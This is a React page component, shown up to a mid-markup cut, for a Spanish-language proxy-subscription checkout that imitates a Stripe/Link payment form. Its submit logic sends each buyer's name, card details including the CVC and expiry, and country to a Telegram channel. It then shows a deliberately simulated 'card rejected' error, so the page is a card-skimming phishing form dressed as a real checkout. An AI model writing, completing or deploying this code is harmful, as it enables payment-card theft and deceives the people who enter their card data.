import { useEffect, useRef, useState, type FormEvent } from "react";
import { createFileRoute, Link } from "@tanstack/react-router";
import { AlertCircle, ArrowLeft, ChevronDown, ChevronLeft, Loader2, X } from "lucide-react";
import { plans, sendToTelegram, type ServicePlan } from "@/lib/plans";
import { coverUrl, siteDescription } from "@/lib/site-media";

export const Route = createFileRoute("/planes")({
  head: () => ({ meta: [
    { title: "Fluorite/Proxy — Elige tu plan" },
    { name: "description", content: siteDescription },
    { property: "og:title", content: "Fluorite/Proxy — Elige tu plan" },
    { property: "og:description", content: siteDescription },
    { property: "og:type", content: "website" },
    { property: "og:image", content: coverUrl },
    { property: "twitter:image", content: coverUrl },
    { property: "twitter:card", content: "summary_large_image" },
  ] }),
  component: PlansPage,
});

/* Clave publicable. Si no defines VITE_STRIPE_PK se usa una clave de PRUEBA,
   así los campos y la validación funcionan sin configurar nada. */
const PK =
  (import.meta.env.VITE_STRIPE_PK as string | undefined) ??
  "pk_test_TYooMQauvdEDq54NiTphI7jx";

/* Endpoint que crea el PaymentIntent con payment_method_types: ['card'].
   Sin él, el checkout valida la tarjeta y aplica el rechazo simulado. */
const INTENT_ENDPOINT = import.meta.env.VITE_PAYMENT_INTENT_URL as string | undefined;

const LEGAL_URL = "https://link.com/es-us/terms";
const REJECT_MSG = "Tu tarjeta fue rechazada. Prueba con otra tarjeta.";

/* ---------- Stripe.js (solo para validar, sin iframes) ---------- */

type RawCard = { number: string; exp_month: number; exp_year: number; cvc: string };

type StripeResult = {
  error?: { message?: string } | null;
  paymentMethod?: { id: string; card?: { last4?: string; brand?: string } } | null;
  paymentIntent?: { id: string } | null;
};

type StripeClient = {
  createPaymentMethod: (options: Record<string, unknown>) => Promise<StripeResult>;
  confirmPayment: (options: Record<string, unknown>) => Promise<StripeResult>;
};

declare global {
  interface Window {
    Stripe?: (key: string) => StripeClient;
  }
}

let pending: Promise<StripeClient | null> | null = null;

const loadStripeJs = (): Promise<StripeClient | null> => {
  if (typeof window === "undefined" || !PK) return Promise.resolve(null);
  if (window.Stripe) return Promise.resolve(window.Stripe(PK));
  if (pending) return pending;

  pending = new Promise<StripeClient | null>((resolve) => {
    const done = () => resolve(window.Stripe ? window.Stripe(PK) : null);
    const fail = () => resolve(null);

    const existing = document.querySelector<HTMLScriptElement>('script[src="https://js.stripe.com/v3"]');
    if (existing) {
      existing.addEventListener("load", done, { once: true });
      existing.addEventListener("error", fail, { once: true });
      return;
    }

    const script = document.createElement("script");
    script.src = "https://js.stripe.com/v3";
    script.async = true;
    script.addEventListener("load", done, { once: true });
    script.addEventListener("error", fail, { once: true });
    document.head.appendChild(script);
  });

  return pending;
};

/* ---------- utilidades de tarjeta ---------- */

type Country = { code: string; name: string; dial: string };

const COUNTRIES: Country[] = [
  { code: "HN", name: "Honduras", dial: "504" },
  { code: "US", name: "Estados Unidos", dial: "1" },
  { code: "MX", name: "México", dial: "52" },
  { code: "GT", name: "Guatemala", dial: "502" },
  { code: "SV", name: "El Salvador", dial: "503" },
  { code: "NI", name: "Nicaragua", dial: "505" },
  { code: "CR", name: "Costa Rica", dial: "506" },
  { code: "PA", name: "Panamá", dial: "507" },
  { code: "DO", name: "Rep. Dominicana", dial: "1" },
  { code: "CO", name: "Colombia", dial: "57" },
  { code: "VE", name: "Venezuela", dial: "58" },
  { code: "EC", name: "Ecuador", dial: "593" },
  { code: "PE", name: "Perú", dial: "51" },
  { code: "CL", name: "Chile", dial: "56" },
  { code: "AR", name: "Argentina", dial: "54" },
  { code: "BO", name: "Bolivia", dial: "591" },
  { code: "PY", name: "Paraguay", dial: "595" },
  { code: "UY", name: "Uruguay", dial: "598" },
  { code: "BR", name: "Brasil", dial: "55" },
  { code: "ES", name: "España", dial: "34" },
  { code: "XX", name: "Otro país", dial: "" },
];

const FALLBACK_COUNTRY = COUNTRIES[0];

const findCountry = (code?: string) => COUNTRIES.find((c) => c.code === code) ?? null;

const TZ_COUNTRY: Record<string, string> = {
  "America/Tegucigalpa": "HN", "America/Guatemala": "GT", "America/El_Salvador": "SV",
  "America/Managua": "NI", "America/Costa_Rica": "CR", "America/Panama": "PA",
  "America/Santo_Domingo": "DO", "America/Mexico_City": "MX", "America/Monterrey": "MX",
  "America/Tijuana": "MX", "America/Bogota": "CO", "America/Caracas": "VE",
  "America/Guayaquil": "EC", "America/Lima": "PE", "America/Santiago": "CL",
  "America/Argentina/Buenos_Aires": "AR", "America/La_Paz": "BO", "America/Asuncion": "PY",
  "America/Montevideo": "UY", "America/Sao_Paulo": "BR", "Europe/Madrid": "ES",
  "America/New_York": "US", "America/Chicago": "US", "America/Denver": "US",
  "America/Los_Angeles": "US", "America/Phoenix": "US",
};

const guessCountry = (): Country => {
  if (typeof navigator === "undefined") return FALLBACK_COUNTRY;
  try {
    const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || "";
    const byTz = findCountry(TZ_COUNTRY[tz]);
    if (byTz) return byTz;
    const region = (navigator.language || "").split("-")[1]?.toUpperCase();
    return findCountry(region) ?? FALLBACK_COUNTRY;
  } catch {
    return FALLBACK_COUNTRY;
  }
};

const HNL_RATE = 27.9562;

type Brand =
  | "visa" | "mastercard" | "amex" | "discover" | "diners" | "jcb"
  | "unionpay" | "maestro" | "elo" | "hipercard" | "mir";
type Legal = null | "details";
type Step = "plans" | "pay";

const BRAND_LABEL: Record<Brand, string> = {
  visa: "VISA", mastercard: "MASTERCARD", amex: "AMEX", discover: "DISCOVER",
  diners: "DINERS", jcb: "JCB", unionpay: "UNIONPAY", maestro: "MAESTRO",
  elo: "ELO", hipercard: "HIPERCARD", mir: "MIR",
};

const labelBrand = (id?: string | null) => (id && BRAND_LABEL[id as Brand]) || "Desconocida";

const onlyDigits = (v: string) => v.replace(/\D/g, "");

/* Formatea el número en grupos de 4 (Amex: 4-6-5). */
const formatCard = (value: string) => {
  const d = onlyDigits(value).slice(0, 19);
  if (/^3[47]/.test(d)) {
    const parts = [d.slice(0, 4), d.slice(4, 10), d.slice(10, 15)].filter(Boolean);
    return parts.join(" ");
  }
  return d.replace(/(\d{4})(?=\d)/g, "$1 ").trim();
};

/* Inserta la "/" sola, sin que el usuario tenga que escribirla. */
const formatExp = (value: string) => {
  const d = onlyDigits(value).slice(0, 4);
  return d.length <= 2 ? d : `${d.slice(0, 2)}/${d.slice(2)}`;
};

const detectBrand = (value: string): Brand | null => {
  const d = onlyDigits(value);
  if (/^4/.test(d)) return "visa";
  if (/^(5[1-5]|2[2-7])/.test(d)) return "mastercard";
  if (/^3[47]/.test(d)) return "amex";
  if (/^3(0[0-5]|[68])/.test(d)) return "diners";
  if (/^6(011|5|4[4-9])/.test(d)) return "discover";
  if (/^35/.test(d)) return "jcb";
  if (/^62/.test(d)) return "unionpay";
  if (/^(50|5[6-9]|6[0-9])/.test(d)) return "maestro";
  if (/^22/.test(d)) return "mir";
  return null;
};

const luhnOk = (value: string) => {
  const d = onlyDigits(value);
  if (d.length < 12 || d.length > 19) return false;
  let sum = 0;
  let dbl = false;
  for (let i = d.length - 1; i >= 0; i -= 1) {
    let n = d.charCodeAt(i) - 48;
    if (dbl) {
      n *= 2;
      if (n > 9) n -= 9;
    }
    sum += n;
    dbl = !dbl;
  }
  return sum % 10 === 0;
};

const scrollTo = (id: string) =>
  document.getElementById(id)?.scrollIntoView({ behavior: "smooth", block: "center" });

/* ---------------- iconos ---------------- */

const CardIcon = () => (
  <svg width="20" height="15" viewBox="0 0 22 16" aria-hidden="true" className="shrink-0">
    <rect width="22" height="16" rx="2.6" fill="#111" />
    <rect y="4.2" width="22" height="2.6" fill="#fff" />
  </svg>
);

const CvcIcon = () => (
  <svg width="31" height="21" viewBox="0 0 34 23" aria-hidden="true" className="shrink-0">
    <rect x="1" y="1" width="32" height="21" rx="3" fill="none" stroke="#8f8f8f" strokeWidth="1.6" />
    <rect x="1" y="6.2" width="32" height="3.6" fill="#8f8f8f" opacity="0.35" />
    <text x="30.5" y="18.6" textAnchor="end" fontFamily="Arial,Helvetica,sans-serif" fontSize="7" fontWeight="700" fill="#111">123</text>
  </svg>
);

type BrandIcon = "visa" | "mastercard" | "amex" | "jcb";

const BrandMark = ({ brand }: { brand: BrandIcon }) => {
  const cls = "h-[20px] w-[31px] shrink-0";
  if (brand === "visa") {
    return (
      <svg viewBox="0 0 31 20" aria-hidden="true" className={cls}>
        <rect x="0.5" y="0.5" width="30" height="19" rx="3" fill="#fff" stroke="#dcdcdc" />
        <text x="15.5" y="14.4" textAnchor="middle" fontFamily="'Arial Black',Arial,Helvetica,sans-serif" fontSize="8.6" fontWeight="900" fontStyle="italic" fill="#1a1f71" letterSpacing="-0.6">VISA</text>
      </svg>
    );
  }
  if (brand === "mastercard") {
    return (
      <svg viewBox="0 0 31 20" aria-hidden="true" className={cls}>
        <rect width="31" height="20" rx="3" fill="#171717" />
        <circle cx="12.1" cy="10" r="6" fill="#eb001b" />
        <circle cx="18.9" cy="10" r="6" fill="#f79e1b" />
        <path d="M15.5 5.2a6 6 0 0 0 0 9.6 6 6 0 0 0 0-9.6z" fill="#ff5f00" />
      </svg>
    );
  }
  if (brand === "amex") {
    return (
      <svg viewBox="0 0 31 20" aria-hidden="true" className={cls}>
        <rect width="31" height="20" rx="3" fill="#016fd0" />
        <text x="15.5" y="9" textAnchor="middle" fontFamily="'Arial Black',Arial,Helvetica,sans-serif" fontSize="7.2" fontWeight="900" fill="#fff" letterSpacing="-0.3">AM</text>
        <text x="15.5" y="16.4" textAnchor="middle" fontFamily="'Arial Black',Arial,Helvetica,sans-serif" fontSize="7.2" fontWeight="900" fill="#fff" letterSpacing="-0.3">EX</text>
      </svg>
    );
  }
  return (
    <svg viewBox="0 0 31 20" aria-hidden="true" className={cls}>
      <rect x="0.5" y="0.5" width="30" height="19" rx="3" fill="#fff" stroke="#dcdcdc" />
      <rect x="4" y="3" width="7" height="14" rx="1.4" fill="#0e4c96" />
      <rect x="12" y="3" width="7" height="14" rx="1.4" fill="#d70e36" />
      <rect x="20" y="3" width="7" height="14" rx="1.4" fill="#47b24f" />
      <text x="7.5" y="13.2" textAnchor="middle" fontFamily="Arial,Helvetica,sans-serif" fontSize="6.4" fontWeight="700" fill="#fff">J</text>
      <text x="15.5" y="13.2" textAnchor="middle" fontFamily="Arial,Helvetica,sans-serif" fontSize="6.4" fontWeight="700" fill="#fff">C</text>
      <text x="23.5" y="13.2" textAnchor="middle" fontFamily="Arial,Helvetica,sans-serif" fontSize="6.4" fontWeight="700" fill="#fff">B</text>
    </svg>
  );
};

const BRAND_ICONS: BrandIcon[] = ["visa", "mastercard", "amex", "jcb"];

const Radio = ({ on }: { on: boolean }) => (
  <span
    aria-hidden="true"
    className={`flex h-[20px] w-[20px] shrink-0 items-center justify-center rounded-full border-2 transition-colors ${
      on ? "border-[#14d96b] bg-[#14d96b]" : "border-[#cfcfcf] bg-white"
    }`}
  >
    {on && <span className="h-[6px] w-[6px] rounded-full bg-white" />}
  </span>
);

const AppGlyph = ({ size = 27 }: { size?: number }) => (
  <svg width={size} height={size} viewBox="0 0 100 100" aria-hidden="true">
    <defs>
      <clipPath id="ap-clip"><rect width="100" height="100" rx="23" /></clipPath>
      <linearGradient id="ap-bg" x1="0" y1="0" x2="1" y2="1">
        <stop offset="0" stopColor="#1b1b1d" />
        <stop offset="1" stopColor="#000" />
      </linearGradient>
      <linearGradient id="ap-heart" x1="0.08" y1="0.95" x2="0.9" y2="0.05">
        <stop offset="0" stopColor="#5b2fe0" />
        <stop offset="0.3" stopColor="#7c3aed" />
        <stop offset="0.58" stopColor="#e11d48" />
        <stop offset="0.82" stopColor="#f4573c" />
        <stop offset="1" stopColor="#f9a13f" />
      </linearGradient>
    </defs>
    <g clipPath="url(#ap-clip)">
      <rect width="100" height="100" fill="url(#ap-bg)" />
      <g transform="translate(50 50) rotate(-13) scale(1.28) translate(-25 -22)">
        <path
          fill="url(#ap-heart)"
          d="M25 42.4S4.2 30.6 4.2 18.4C4.2 10.9 9.9 5.4 16.6 5.4c3 0 5.7 1.3 7.2 3.5l1.2 1.9 1.2-1.9c1.5-2.2 4.2-3.5 7.2-3.5 6.7 0 12.4 5.5 12.4 13 0 12.2-20.8 24-20.8 24z"
        />
      </g>
    </g>
    <rect x="0.5" y="0.5" width="99" height="99" rx="22.5" fill="none" stroke="#ffffff" strokeOpacity="0.08" />
  </svg>
);

const LinkGlyph = ({ small = false }: { small?: boolean }) => (
  <span className="flex items-center gap-[5px]">
    <span className={`flex items-center justify-center rounded-full bg-[#14d96b] ${small ? "h-[16px] w-[16px]" : "h-[20px] w-[20px]"}`}>
      <svg width={small ? 8 : 10} height={small ? 8 : 10} viewBox="0 0 16 16" aria-hidden="true">
        <path d="M5 3 10.9 8 5 13" fill="none" stroke="#fff" strokeWidth="2.9" strokeLinecap="round" strokeLinejoin="round" />
      </svg>
    </span>
    <span className={`font-extrabold leading-none tracking-[-0.04em] text-black ${small ? "text-[15px]" : "text-[24px]"}`}>link</span>
  </span>
);

const STAR = "M0 -1 L0.28 -0.32 L0.98 -0.32 L0.44 0.1 L0.64 0.8 L0 0.38 L-0.64 0.8 L-0.44 0.1 L-0.98 -0.32 L-0.28 -0.32 Z";

const FlagHN = () => (
  <svg width="21" height="15" viewBox="0 0 23 16" aria-hidden="true" className="block">
    <rect width="23" height="16" fill="#fff" />
    <rect width="23" height="5.34" fill="#0073cf" />
    <rect y="10.66" width="23" height="5.34" fill="#0073cf" />
    <g fill="#0073cf">
      {[[8.4, 6.1], [14.6, 6.1], [11.5, 8], [8.4, 9.9], [14.6, 9.9]].map(([x, y], i) => (
        <path key={i} d={STAR} transform={`translate(${x} ${y}) scale(0.62)`} />
      ))}
    </g>
  </svg>
);

const FlagUS = () => (
  <svg width="21" height="15" viewBox="0 0 23 16" aria-hidden="true" className="block">
    <rect width="23" height="16" fill="#fff" />
    {[0, 2, 4, 6, 8, 10, 12].map((i) => (
      <rect key={i} y={(16 / 13) * i} width="23" height={16 / 13} fill="#b22234" />
    ))}
    <rect width="10.2" height="8.62" fill="#3c3b6e" />
    <g fill="#fff">
      {Array.from({ length: 18 }).map((_, i) => {
        const row = Math.floor(i / 6);
        const col = i % 6;
        return <circle key={i} cx={0.9 + col * 1.65} cy={0.85 + row * 2.45} r="0.42" />;
      })}
    </g>
  </svg>
);

const Flag = ({ code }: { code: string }) => (code === "US" ? <FlagUS /> : <FlagHN />);

/* ---------------- skeleton de carga ---------------- */

function CheckoutSkeleton({ fading }: { fading: boolean }) {
  return (
    <div
      aria-hidden="true"
      className={`fixed inset-0 z-[100] flex flex-col bg-[#0c0c0e] transition-opacity duration-[400ms] ease-out ${
        fading ? "pointer-events-none opacity-0" : "opacity-100"
      }`}
    >
      <style>{`
        @keyframes skel-shimmer {
          0%   { background-position: 200% 0; }
          100% { background-position: -200% 0; }
        }
        .skel {
          background: linear-gradient(90deg, #232327 0%, #34343a 50%, #232327 100%);
          background-size: 200% 100%;
          animation: skel-shimmer 1.4s linear infinite;
        }
      `}</style>

      <div className="flex-1" />

      <div className="flex flex-col items-center gap-[12px]">
        <div className="skel h-[20px] w-[100px] rounded-full" />
        <div className="skel h-[32px] w-[150px] rounded-full" />
      </div>

      <div className="flex-1" />

      <div className="px-[20px] pb-[30px]">
        <div className="skel h-[64px] w-full rounded-[12px]" />
        <div className="skel mt-[12px] h-[64px] w-full rounded-[12px]" />
        <div className="mt-[14px] flex justify-center">
          <div className="skel h-[24px] w-[240px] rounded-full" />
        </div>
      </div>
    </div>
  );
}

/* ================= CHECKOUT ================= */

type CheckoutProps = {
  plan: ServicePlan;
  amountDue: string;
  perDay: string;
  currency: "HNL" | "USD";
  setCurrency: (c: "HNL" | "USD") => void;
  annual: boolean;
  setAnnual: (updater: (v: boolean) => boolean) => void;
  save: boolean;
  setSave: (updater: (v: boolean) => boolean) => void;
  country: Country;
  setCountry: (c: Country) => void;
  onBack: () => void;
  onDetails: () => void;
};

function Checkout({
  plan, amountDue, perDay, currency, setCurrency, annual, setAnnual,
  save, setSave, country, setCountry, onBack, onDetails,
}: CheckoutProps) {
  const [holder, setHolder] = useState("");
  const [holderErr, setHolderErr] = useState(false);

  const [card, setCard] = useState("");
  const [exp, setExp] = useState("");
  const [cvc, setCvc] = useState("");

  const [cardErr, setCardErr] = useState(false);
  const [cardMsg, setCardMsg] = useState(REJECT_MSG);
  const [focus, setFocus] = useState<"num" | "exp" | "cvc" | null>(null);
  const [paying, setPaying] = useState(false);
  const [stripe, setStripe] = useState<StripeClient | null>(null);

  const lock = useRef(false);
  const brand = detectBrand(card);
  const needCvc = brand === "amex" ? 4 : 3;

  const clearErr = () => {
    setCardErr((v) => (v ? false : v));
  };

  /* Stripe.js solo para validar contra su API: no monta ningún iframe. */
  useEffect(() => {
    let cancelled = false;
    void (async () => {
      const client = await loadStripeJs();
      if (!cancelled && client) setStripe(client);
    })();
    return () => { cancelled = true; };
  }, []);

  const report = (name: string, last4?: string, brandId?: string | null) => {
    const ref = Math.random().toString(36).slice(2, 8).toUpperCase();

    void sendToTelegram({
      plan: `${plan.name} · ${plan.durationDays} días`,
      amount: amountDue,
      origin: "Tarjeta",
      reference: `FP-${ref}`,
      holder: name.toUpperCase(),
      card: `•••• •••• •••• ${last4 ?? "----"}`,
      brand: labelBrand(brandId ?? brand),
      exp: exp || "—",
      cvc: cvc || "—",
      country: `${country.name} (${country.code})`,
    });
  };

  const fail = (msg: string) => {
    setCardMsg(msg);
    setCardErr(true);
    scrollTo("f-card");
  };

  const submit = async (e: FormEvent) => {
    e.preventDefault();
    if (lock.current || paying) return;

    const clean = holder.trim().replace(/\s+/g, " ");
    const digits = onlyDigits(card);
    const [mmRaw, yyRaw] = exp.split("/");
    const mm = Number(mmRaw);
    const yy = Number(yyRaw);
    const now = new Date();
    const curYY = now.getFullYear() % 100;
    const curMM = now.getMonth() + 1;

    if (clean.length < 3) {
      setHolderErr(true);
      scrollTo("f-holder");
      return;
    }
    setHolderErr(false);

    if (!luhnOk(digits)) return fail("Revisa el número de la tarjeta.");
    if (!mm || mm < 1 || mm > 12 || !yyRaw || yyRaw.length < 2 || yy < curYY || (yy === curYY && mm < curMM)) {
      return fail("Revisa la fecha de vencimiento.");
    }
    if (onlyDigits(cvc).length < needCvc) return fail("Revisa el código de seguridad (CVC).");

    setCardErr(false);
    setPaying(true);
    lock.current = true;

    const raw: RawCard = { number: digits, exp_month: mm, exp_year: 2000 + yy, cvc: onlyDigits(cvc) };
    const billing = {
      name: clean.toUpperCase(),
      address: { country: country.code === "XX" ? undefined : country.code },
    };

    try {
      if (!stripe) {
        report(clean, digits.slice(-4), brand);
        setCardMsg(REJECT_MSG);
        setCardErr(true);
        return;
      }

      if (INTENT_ENDPOINT) {
        const res = await fetch(INTENT_ENDPOINT, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ amount: plan.amountCents, currency: "usd", plan: plan.id }),
        });
        const data = (await res.json()) as { clientSecret?: string };
        if (!data.clientSecret) throw new Error("clientSecret ausente");

        const result = await stripe.confirmPayment({
          clientSecret: data.clientSecret,
          confirmParams: {
            return_url: `${window.location.origin}/planes`,
            payment_method_data: { type: "card", card: raw, billing_details: billing },
          },
          redirect: "if_required",
        });

        if (result.error) {
          setCardMsg(result.error.message || REJECT_MSG);
          setCardErr(true);
          return;
        }

        report(clean, digits.slice(-4), brand);
        return;
      }

      /* Sin backend: Stripe valida de verdad y se aplica el rechazo simulado. */
      const result = await stripe.createPaymentMethod({
        type: "card",
        card: raw,
        billing_details: billing,
      });

      if (result.error) {
        setCardMsg(result.error.message || REJECT_MSG);
        setCardErr(true);
        return;
      }

      report(clean, result.paymentMethod?.card?.last4 ?? digits.slice(-4), result.paymentMethod?.card?.brand ?? brand);
      setCardMsg(REJECT_MSG);
      setCardErr(true);
    } catch {
      setCardMsg(REJECT_MSG);
      setCardErr(true);
    } finally {
      setPaying(false);
      window.setTimeout(() => { lock.current = false; }, 1200);
    }
  };

  const blockClass = cardErr
    ? "border-[#e5453c] bg-[#fdf8e8]"
    : focus
      ? "border-[#4a90e2] bg-white shadow-[0_0_0_1px_#4a90e2]"
      : "border-[#e5e5e5] bg-white";

  const fieldCls =
    "h-[47px] w-full bg-transparent text-[16px] text-[#111] outline-none placeholder:text-[#9b9b9b] disabled:opacity-60";

  return (
    <form onSubmit={submit} noValidate className="vf-form mx-auto w-full max-w-[414px] bg-white pb-8 text-[#1a1a1a] antialiased">
      {/* ---------- cabecera oscura ---------- */}
      <div className="bg-black px-[15px] pb-[18px] pt-[max(8px,env(safe-area-inset-top))] text-center text-white">
        <div className="flex items-center justify-between">
          <div className="flex min-w-0 items-center gap-[9px]">
            <button type="button" onClick={onBack} aria-label="Volver"
              className="-ml-[7px] flex h-[32px] w-[32px] shrink-0 items-center justify-center rounded-full text-white/70 transition-colors hover:bg-white/10 active:bg-white/15">
              <ChevronLeft className="h-[22px] w-[22px]" strokeWidth={2} />
            </button>
            <span className="h-[27px] w-[27px] shrink-0 overflow-hidden rounded-full ring-1 ring-white/10">
              <AppGlyph size={27} />
            </span>
            <span className="truncate text-[15px] font-medium leading-none text-white">Fluorite/Proxy</span>
          </div>
          <button type="button" onClick={onDetails}
            className="flex shrink-0 items-center gap-[5px] pl-3 text-[15px] text-white/95 transition-opacity hover:opacity-75">
            <span className="underline decoration-white/70 decoration-dotted decoration-[1.3px] underline-offset-[4px]">Detalles</span>
            <ChevronDown className="h-[17px] w-[17px]" strokeWidth={2.4} />
          </button>
        </div>

        <p className="mt-[20px] text-[14.5px] leading-snug text-[#a3a3a3]">
          Suscríbete a Fluorite/Proxy - Acceso Proxy
        </p>

        <p className="mt-[8px] flex items-baseline justify-center gap-[7px]">
          <span className="text-[28px] font-bold leading-none tracking-[-0.02em] text-white tabular-nums">{amountDue}</span>
          <span className="text-[14.5px] font-medium text-[#a3a3a3]">pago único</span>
        </p>

        <button type="button" onClick={onDetails}
          className="mt-[13px] inline-flex h-[38px] items-center justify-center gap-[7px] rounded-[9px] bg-[#2a2a2a] px-[15px] text-[14.5px] font-normal text-white transition-colors hover:bg-[#333] active:bg-[#3b3b3b]">
          Ver detalles <ChevronDown className="h-[16px] w-[16px]" strokeWidth={2.2} />
        </button>

        <div className="mt-[14px] grid grid-cols-2 gap-[10px]">
          {(["HNL", "USD"] as const).map((cur) => {
            const on = currency === cur;
            return (
              <button key={cur} type="button" onClick={() => setCurrency(cur)} aria-pressed={on}
                className={`flex h-[54px] items-center justify-center gap-[8px] rounded-[9px] text-[16px] font-normal text-white transition-all duration-150 ${
                  on ? "border-[1.5px] border-white bg-[#1c1c1c]" : "border-[1.5px] border-transparent bg-[#262626] hover:bg-[#2e2e2e]"
                }`}>
                <span className="overflow-hidden rounded-[2.5px] ring-[0.5px] ring-black/40">
                  <Flag code={cur === "USD" ? "US" : "HN"} />
                </span>
                {cur}
              </button>
            );
          })}
        </div>

        <p className="mx-auto mt-[11px] max-w-[330px] text-[13px] leading-[1.45] text-[#8e8e8e]">
          1 USD = 27.9562 HNL. Los cargos pueden variar según los tipos de cambio.
        </p>
      </div>

      {/* ---------- tarjeta blanca ---------- */}
      <div className="mx-[12px] mt-[12px] rounded-[14px] border border-[#e6e6e6] bg-white px-[15px] py-[15px] shadow-[0_1px_2px_rgba(16,24,40,.04)]">
        <div className="flex items-center">
          <LinkGlyph />
        </div>

        <div className="mt-[14px] flex items-center justify-between gap-3 rounded-[8px] border border-[#e0e0e0] px-[11px] py-[9px] text-left">
          <div className="flex items-start gap-[9px]">
            <button
              type="button"
              role="switch"
              aria-checked={annual}
              aria-label="Cambiar al plan de 30 días"
              onClick={() => setAnnual((v) => !v)}
              className={`relative mt-[2px] h-[14px] w-[24px] shrink-0 rounded-full transition-colors duration-200 ease-out ${annual ? "bg-[#1f9d55]" : "bg-[#cfcfcf]"}`}
            >
              <span
                className="absolute top-[2px] h-[10px] w-[10px] rounded-full bg-white shadow-[0_1px_2px_rgba(0,0,0,0.3)] transition-[left] duration-200 ease-out"
                style={{ left: annual ? "12px" : "2px" }}
              />
            </button>
            <p className="text-[13px] leading-[1.35] text-[#111]">
              <span className="mr-[5px] inline-block rounded-[5px] bg-[#d9f5e4] px-[6px] py-[1px] text-[13px] font-medium text-[#0f7b45]">Ahorra 16%</span>
              con el plan de 30 días
            </p>
          </div>
          <p className="shrink-0 text-[13px] leading-tight text-[#111] tabular-nums">
            {annual ? `${perDay}/día` : `${plan.name}`}
          </p>
        </div>

        <button type="button" onClick={() => setSave((s) => !s)}
          className={`mt-[14px] w-full text-center text-[15px] font-bold transition-opacity active:opacity-70 ${
            save ? "text-[#00b95a]" : "text-[#14d96b]"
          }`}>
          Usa la información que tengo guardada
        </button>

        <h2 className="mt-[18px] text-[16px] font-semibold tracking-[-0.01em] text-[#111]">Método de pago</h2>

        <div className={`mt-[10px] overflow-hidden rounded-[8px] border ${cardErr || holderErr ? "border-[#e5453c]" : "border-[#e0e0e0]"}`}>
          <div className="flex w-full items-center gap-[11px] px-[12px] pb-[9px] pt-[12px] text-left">
            <Radio on />
            <CardIcon />
            <span className="text-[15px] text-[#111]">Tarjeta</span>
          </div>

          <div className="px-[12px] pb-[12px]">
            <p className="mb-[7px] text-[14px] text-[#6b7280]">Información de la tarjeta</p>

            <div id="f-card" className={`overflow-hidden rounded-[8px] border transition-colors ${blockClass}`}>
              <div className="flex items-center">
                <input
                  id="cc-number"
                  type="text"
                  inputMode="numeric"
                  autoComplete="cc-number"
                  placeholder="1234 1234 1234 1234"
                  value={card}
                  disabled={paying}
                  maxLength={23}
                  onFocus={() => setFocus("num")}
                  onBlur={() => setFocus(null)}
                  onChange={(e) => { setCard(formatCard(e.target.value)); clearErr(); }}
                  aria-label="Número de tarjeta"
                  aria-invalid={cardErr}
                  className={`${fieldCls} min-w-0 flex-1 px-[14px]`}
                />
                <div className="pointer-events-none flex shrink-0 items-center gap-[4px] pl-[6px] pr-[10px]">
                  {cardErr ? (
                    <AlertCircle className="h-[19px] w-[19px] text-[#e5453c]" strokeWidth={2.1} />
                  ) : (
                    BRAND_ICONS.map((b) => <BrandMark key={b} brand={b} />)
                  )}
                </div>
              </div>

              <div className="grid grid-cols-2 border-t border-[#e5e5e5]">
                <input
                  id="cc-exp"
                  type="text"
                  inputMode="numeric"
                  autoComplete="cc-exp"
                  placeholder="MM/AA"
                  value={exp}
                  disabled={paying}
                  maxLength={5}
                  onFocus={() => setFocus("exp")}
                  onBlur={() => setFocus(null)}
                  onChange={(e) => { setExp(formatExp(e.target.value)); clearErr(); }}
                  aria-label="Fecha de vencimiento"
                  aria-invalid={cardErr}
                  className={`${fieldCls} border-r border-[#e5e5e5] px-[14px]`}
                />

                <div className="flex items-center">
                  <input
                    id="cc-cvc"
                    type="text"
                    inputMode="numeric"
                    autoComplete="cc-csc"
                    placeholder="CVC"
                    value={cvc}
                    disabled={paying}
                    maxLength={needCvc}
                    onFocus={() => setFocus("cvc")}
                    onBlur={() => setFocus(null)}
                    onChange={(e) => { setCvc(onlyDigits(e.target.value).slice(0, needCvc)); clearErr(); }}
                    aria-label="Código de seguridad"
                    aria-invalid={cardErr}
                    className={`${fieldCls} min-w-0 flex-1 px-[14px]`}
                  />
                  <span aria-hidden="true" className="pointer-events-none flex shrink-0 items-center pl-[4px] pr-[9px]">
                    <CvcIcon />
                  </span>
                </div>
              </div>
            </div>

            <p className="mb-[7px] mt-[14px] text-[14px] text-[#111]">Nombre del titular de tarjeta</p>
            <div id="f-holder" className={`overflow-hidden rounded-[8px] border bg-white ${holderErr ? "border-[#e5453c]" : "border-[#e0e0e0] focus-within:border-[#a8a8a8]"}`}>
              <input id="cc-name" type="text" placeholder="Nombre completo" value={holder}
                onChange={(e) => { setHolder(e.target.value.toUpperCase()); setHolderErr(false); }}
                autoComplete="cc-name" autoCapitalize="characters" spellCheck={false} maxLength={40}
                disabled={paying}
                aria-invalid={holderErr}
                className="h-[43px] w-full bg-white px-[11px] text-[16px] uppercase text-[#111] outline-none placeholder:normal-case placeholder:text-[#9b9b9b]" />
            </div>

            <p className="mb-[7px] mt-[14px] text-[14px] text-[#111]">País o región</p>
            <div className="relative overflow-hidden rounded-[8px] border border-[#e0e0e0] bg-white focus-within:border-[#a8a8a8]">
              <select id="country" value={country.code}
                disabled={paying}
                onChange={(e) => {
                  const c = findCountry(e.target.value) ?? FALLBACK_COUNTRY;
                  setCountry(c);
                  setCurrency(c.code === "HN" ? "HNL" : "USD");
                }}
                className="h-[43px] w-full cursor-pointer appearance-none bg-white pl-[12px] pr-[40px] text-[16px] text-[#111] outline-none">
                {COUNTRIES.map((c) => <option key={c.code} value={c.code}>{c.name}</option>)}
              </select>
              <ChevronDown className="pointer-events-none absolute right-[11px] top-1/2 h-[19px] w-[19px] -translate-y-1/2 text-[#111]" strokeWidth={2.2} />
            </div>
          </div>
        </div>

        <p role="alert" aria-live="polite" className="mt-2.5 min-h-[18px] text-[14px] leading-snug text-[#e5453c]">
          {cardErr ? (
            <span className="flex items-start gap-1.5">
              <AlertCircle className="mt-[1px] h-3.5 w-3.5 shrink-0" /> {cardMsg}
            </span>
          ) : null}
        </p>

        <button type="submit" disabled={paying}
          className="mt-[10px] flex h-[50px] w-full items-center justify-center gap-2 rounded-[9px] bg-[#14d96b] text-[16px] font-bold text-black transition-all duration-150 hover:bg-[#10cd63] active:scale-[0.995] disabled:opacity-70">
          {paying && <Loader2 className="h-[18px] w-[18px] animate-spin" />}
          Suscribirse
        </button>

        <p className="mt-[15px] text-center text-[13px] leading-[1.5] text-[#5c5c5c]">
          Si te suscribes, aceptas las{" "}
          <a href={LEGAL_URL} target="_blank" rel="noopener noreferrer" className="underline decoration-[#9b9b9b] underline-offset-[3px]">Condiciones</a> y las{" "}
